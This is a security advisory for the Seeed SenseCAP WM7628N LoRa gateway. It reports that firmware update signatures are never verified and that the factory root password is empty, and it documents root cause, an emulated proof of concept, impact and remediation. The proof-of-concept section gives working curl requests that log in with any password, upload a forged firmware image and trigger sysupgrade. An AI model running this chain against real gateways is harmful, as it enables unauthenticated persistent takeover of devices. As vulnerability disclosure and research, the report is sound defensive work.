# Seeed Studio SenseCAP WM7628N — firmware update signature is never verified (fail-open): unsigned sysupgrade images are reported valid and flashed

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-287 (empty factory root password) |
| CVSS 3.1 | 9.8 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (as shipped, see Impact; 7.2 with PR:H once an admin password is set) |
| Affected firmware | `openwrt-21.02.0-ramips-mt76x8-sensecap_wm7628n-squashfs-sysupgrade-EU868-4G.bin` (release v1.0.0, OpenWrt 21.02.0 r16279-5cc0535800) |
| SHA-256 | `77f2aae9b41183e2e1659a7ca39267420562dd65e5e79e5ed4f7c8f3aa1ba82a` |
| Vendor | Seeed Studio |
| Firmware ID | B06-27 |
| Report date | 2026-12-28 |

## Summary
The SenseCAP WM7628N (EU868-4G) LoRa gateway ships an OpenWrt 21.02 sysupgrade image that carries vendor
metadata and a usign/ucert signature (key `6da251c72280eafd`), and the matching public key is distributed in
`/etc/opkg/keys`. On the device the signature is nevertheless never verified: `lib/upgrade/fwtool.sh` returns
success whenever `/usr/bin/ucert` is missing (it is not shipped) and `REQUIRE_IMAGE_SIGNATURE` is not `1`
(it is never set anywhere), and `/usr/libexec/validate_firmware_image` then reports `"fwtool_signature": true`.
Any sysupgrade file that merely carries the stock metadata block is accepted and written to the `firmware` MTD
partition. Because the factory root password is empty, LuCI accepts any password for `root`, so an attacker who
can reach the web interface needs no credentials at all to flash an arbitrary image and take full control of the gateway.

## Vulnerability Details

**1. The vendor signs its images, and ships the key.** File layout of the firmware (offsets verified on the image itself):
uImage header (kernel "MIPS OpenWrt Linux-5.4.143") at 0x0, squashfs at 0x1F12B7 (6559106 bytes, ends at 0x832839),
padding, metadata JSON at 0x84000C (`"supported_devices":["sensecap,wm7628n"]`), signature block at
0x840101-0x840315 (532 bytes: 16-byte fwtool chunk header + 516-byte ucert blob, `untrusted comment: signed by
key 6da251c72280eafd`, embedded `pubkey` = "Local build key"), final 16-byte trailer at 0x840315 (`FWx0`).
`rootfs/etc/opkg/keys/6da251c72280eafd` holds that same "Local build key".

**2. The device never runs the verification (root cause).** `fwtool_check_signature()` in `rootfs/lib/upgrade/fwtool.sh`
returns 0 as soon as it notices that `/usr/bin/ucert` does not exist, unless `REQUIRE_IMAGE_SIGNATURE` is `1`.
The firmware contains no `ucert` binary (and no `ucert` package in `/usr/lib/opkg/status`), and the variable is
only ever read (`fwtool.sh:5,14,17`), never assigned: `lib/upgrade/platform.sh:6` sets only `REQUIRE_IMAGE_METADATA=1`
and `platform_check_image()` (`platform.sh:11-13`) is a bare `return 0`.

![image](image/1.png)

`/usr/libexec/validate_firmware_image` turns that exit code into a positive test result, so the user is told
the signature check passed (`fwtool.sh:21-22`, the actual `ucert -V ... -P /etc/opkg/keys` call, is dead code on this
device). What is left is `fwtool_check_image()` (`fwtool.sh:27-92`): a CRC32 plus a device-model comparison against
the attacker-supplied `supported_devices` list — no authenticity check at all.

![image](image/2.png)

**3. The unverified bytes go straight to flash.** `sbin/sysupgrade:322` runs the validator on the uploaded file;
if `valid` is 1 the script continues (`:359-378`) and hands the path to procd (`ubus call system sysupgrade`).
`lib/upgrade/do_stage2:8-9` calls `platform_do_upgrade`, whose default case (`platform.sh:36-38`) runs
`default_do_upgrade` (`lib/upgrade/common.sh:301-310`): `get_image "$1" | mtd write - firmware`. No re-check happens
in between. If `valid` is 0 the operator can still pass `--force` (`sysupgrade:327-334`), and the LuCI page offers
exactly that: `force : [ checkbox, true, '--force' ]` and a "Force upgrade" box (`flash.js:210`, `:279-281`).

**4. No credentials are needed on a factory-fresh device.** `etc/shadow:1` is `root:::0:99999:7:::` (empty hash) and no
uci-defaults script forces a password. LuCI's `user.getpasswd()` returns `nil` for an empty hash and
`user.checkpasswd()` then returns `true` for any password (`usr/lib/lua/luci/sys.lua:509-525`). uhttpd listens on
`0.0.0.0:80`, `0.0.0.0:2002` and `0.0.0.0:443` with `redirect_https 0` (`etc/config/uhttpd:5-14`).

![image](image/3.png)

**Attacker model / preconditions.** Network access to the LuCI web interface (TCP 80/443/2002). On a device that is still
in its as-shipped state (root password never set) the attack is unauthenticated (PR:N). If an administrator has set a
password, the same signature bypass still applies but requires admin login (PR:H) — it then defeats the vendor trust
anchor for any image source, including `sysupgrade http://...` (`sysupgrade:299-305`, plain HTTP accepted).

## Proof of Concept
Scripts are in `poc/`:

* `build_forged_image.py` — builds two sysupgrade files whose payload is a harmless text marker (not working firmware)
  and appends, with the firmware's own `usr/bin/fwtool` (run through `qemu-mipsel -L <rootfs>`), (a) only the stock
  metadata block → `forged_nosig.bin` (4365 bytes, no signature at all), (b) the stock metadata plus the stock image's
  genuine signature block → `forged_vendorsig.bin` (4897 bytes). That signature was made over the stock image bytes, so it
  cannot be valid for the attacker payload; the device does not notice because it never calls the verifier.
* `emu_poc.py` — plays the attack against the emulated device (see next section); `emu_log.json` is the raw capture.

The requests are the ones the LuCI "Backup / Flash Firmware" page itself sends:

```sh
D=192.168.168.1
# 1. log in with ANY password (factory root hash is empty)
curl -si -X POST http://$D/cgi-bin/luci -d 'luci_username=root&luci_password=x'   # 302 + Set-Cookie: sysauth=<SID>
# 2. upload the forged file (flash.js:191)
curl -s -b 'sysauth=<SID>' -F 'sessionid=<SID>' -F 'filename=/tmp/firmware.bin' -F 'filedata=@forged_nosig.bin' http://$D/cgi-bin/cgi-upload
# 3. what the "Continue" button runs (flash.js:333) - no --force needed, the image is reported "valid"
curl -s -b 'sysauth=<SID>' -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"call","params":["<SID>","file","exec",{"command":"/sbin/sysupgrade","params":["/tmp/firmware.bin"]}]}' \
  http://$D/cgi-bin/luci/admin/ubus
```

Result on the emulated device (details and real output below): both forged files give `validate_firmware_image` →
`"fwtool_signature": true, "valid": true`, `sysupgrade --test` exits 0, and `sysupgrade /tmp/firmware.bin` proceeds
to "Commencing upgrade" and feeds the unverified bytes to `mtd write - firmware`.

## Emulation Verification
* **Level:** full-system QEMU (Level 1), `qemu-system-mipsel -M malta -cpu 24Kf -m 256`, kernel `vmlinux-4.19.0-21-4kc-malta`,
  vendor rootfs (OpenWrt 21.02.0, mipsel/musl) booted by the IotAgentQemu live harness; the firmware's own uhttpd, LuCI,
  rpcd, fwtool and sysupgrade ran unmodified. Boot outcome `ReachOK` in 19.1 s, guest port 80 forwarded to 127.0.0.1:38249.
* **Command:**
  `cd ~/IotAgentQemu && ~/.conda/envs/iotverify/bin/python poc/emu_poc.py --rootfs <rootfs copy> --nosig forged_nosig.bin --vendorsig forged_vendorsig.bin --out emu_log.json`
* **Observed (run of 2026-12-28 16:48:49, 26 logged steps):**
  1. `/usr/bin/ucert: No such file or directory`; `grep -rn REQUIRE_IMAGE_SIGNATURE /lib /etc /sbin` lists only the three reads
     in `fwtool.sh`; `head -1 /etc/shadow` → `root:::0:99999:7:::`.
  2. `POST /cgi-bin/luci` with `luci_username=nosuchuser` → `HTTP/1.1 403 Forbidden` (control). Same request with
     `luci_username=root&luci_password=wrong-4a76c3b4` → `HTTP/1.1 302 Found` and `Set-Cookie: sysauth=4ba88af3…`.
  3. `POST /cgi-bin/cgi-upload` stores `forged_nosig.bin` as `/tmp/firmware.bin` (sha256 on device `bd4e0b68…`, equal to the
     uploaded file). `fwtool -q -s` returns 1 (no signature present). `validate_firmware_image` answers
     `"fwtool_signature": true, "fwtool_device_match": true, "valid": true`.
  4. JSON-RPC `file.exec /sbin/sysupgrade --test /tmp/firmware.bin` → `{"code":0}`. JSON-RPC `file.exec /sbin/sysupgrade
     /tmp/firmware.bin` → "Saving config files... Commencing upgrade. Closing all shell sessions." and then
     "Command failed: Not found" (code 4) — that last line is the `ubus call system sysupgrade` hand-off, which cannot
     succeed under the harness because procd is not the init process.
  5. Write stage invoked directly (`default_do_upgrade`): `mtd write - firmware` is called and the data it receives hashes
     to `bd4e0b68…`, i.e. exactly the forged, never-verified file.
  6. `forged_vendorsig.bin`: `fwtool -q -s` returns 0 (a signature block is present), yet `validate_firmware_image` again says
     `"fwtool_signature": true, "valid": true` and `sysupgrade --test` → `{"code":0}`.
  7. Counterfactual: the same file with `REQUIRE_IMAGE_SIGNATURE=1` in the environment is rejected —
     `"fwtool_signature": false, "valid": false`, `sysupgrade --test` → "Image check failed." (exit 1).

![image](image/4_emulation.png)

![image](image/5_emulation.png)

* **Emulation caveats (all disclosed, none changes the conclusion):** the harness init is not procd, so rpcd was started by
  hand and the ubus `system` object is absent (final hand-off fails, see 4); the Malta machine has no MT7628 device tree, so
  `/tmp/sysinfo/board_name` was set by hand to the device's real board name `sensecap,wm7628n` (before that only
  `fwtool_device_match` was false, with `forceable: true`); QEMU has no flash, so for step 5 `mtd` is a stand-in that only
  records its arguments and hashes its input; `etc/config/.mwan3.config` (an mwan3 state file unrelated to upgrading) was
  deleted from the copy used for emulation because the harness profiler cannot parse it; the 403 control response carries a
  LuCI theme error page as body (no `boardinfo` without procd) — status line and `X-LuCI-Login-Required` header are real.
  A real flash write on hardware was not performed; emulation shows the device-side logic up to the `mtd write` call.
* Level 2 (qemu-user) was used only to run the firmware's own `fwtool` while building the forged files.

## Impact
An attacker who can reach the web interface of an as-shipped gateway logs in with an arbitrary password, uploads a
sysupgrade image and flashes it without any warning ("valid", `forceable`), because the device reports a signature check
that never ran. The forged image is written verbatim to the `firmware` partition: the attacker gains persistent, full
control of the gateway (root shell, backdoor, tampered LoRa packet forwarder, captured CUPS/LNS and cellular credentials)
or can brick it. The vendor signature and the key in `/etc/opkg/keys` provide no protection at all. CVSS 9.8 assumes the
factory-default state (PR:N). On a device whose root password has been set the same update path still accepts unsigned
images, but needs admin credentials (PR:H → 7.2); it remains exploitable against a network attacker who can intercept the
plain-HTTP `sysupgrade http://…` download. Related weaknesses seen in the same update code (statically only, not part of the
PoC): `--force` / "Force upgrade" skip every remaining check; LoRa Basics Station (`usr/bin/station`) logs
"No Key. No Sig. UPDATE." (string at 0x5D930) and runs `/tmp/update.bin` when no verification key is provisioned, and no
`sig-*.key` provisioning exists in the rootfs.

## Suggested Remediation
1. Enforce the signature that is already there: ship `ucert` and set `REQUIRE_IMAGE_SIGNATURE=1` in `/lib/upgrade/platform.sh`
   (the counterfactual run above shows this rejects the forged files); never report `fwtool_signature: true` when the check
   was skipped, and drop `--force` / the "Force upgrade" box from the web UI for unsigned images.
2. Do not ship an empty root password hash: force a password at first setup (uci-defaults) and bind LuCI to the LAN side /
   HTTPS only.
3. Harden the remaining update paths: HTTPS + signature check for URL-based `sysupgrade`, and provision an ECDSA
   verification key for CUPS updates of `station`.

## Verification notes
* Re-extracted the squashfs from the firmware itself (slice at 0x1F12B7, 6559106 bytes, `unsquashfs`; 1835 files, 259 symlinks)
  and re-read every cited file with line numbers; all code screenshots are taken verbatim from that extraction.
* Confirmed: no `ucert` binary or package; `REQUIRE_IMAGE_SIGNATURE` only read at `fwtool.sh:5,14,17`; `REQUIRE_IMAGE_METADATA=1`
  and `return 0` in `platform.sh`; `root:::0:99999:7:::`; `sys.lua:509-525`; `sysupgrade:299-305/322/327-334/378`;
  `flash.js:191/203/210/279-281/333`; `station` strings at 0x5C708, 0x5D8C8, 0x5D930, 0x5D948, 0x5D988.
* Corrections to the original analysis report: `REQUIRE_IMAGE_METADATA=1` is at `platform.sh:6` (not :4) and
  `platform_check_image()` at `platform.sh:11-13` (not :10-11); for this board `platform_do_upgrade` takes the `*)` case
  (`platform.sh:36-38`, `default_do_upgrade` at :37, not :30, which belongs to the alfa-network case); `default_do_upgrade`
  spans `common.sh:301-310`. The trailer offsets (JSON 0x84000C, signature 0x840101-0x840315, `FWx0` trailer 0x840315) were
  confirmed. The CUPS/`station` finding of the original report was not re-tested dynamically and is not part of this PoC.
* Not verified: the ucert content signature could not be re-checked with the vendor's `usign` under qemu-user (the exact signed
  byte range is unknown to me), so the statement that the attached signature is invalid for the forged payload rests on how the
  file was built, not on a failed verification output. Firewall/WAN reachability of the web interface and the bootloader were
  not analysed.

## References
- Firmware URL: https://github.com/Seeed-Solution/LoRa_Gateway_OpenWRT/releases/download/v1.0.0/openwrt-21.02.0-ramips-mt76x8-sensecap_wm7628n-squashfs-sysupgrade-EU868-4G.bin
- Firmware ID: B06-27
- OpenWrt `package/base-files/files/lib/upgrade/fwtool.sh` and `package/system/ucert` (upstream code the device-side check is taken from)
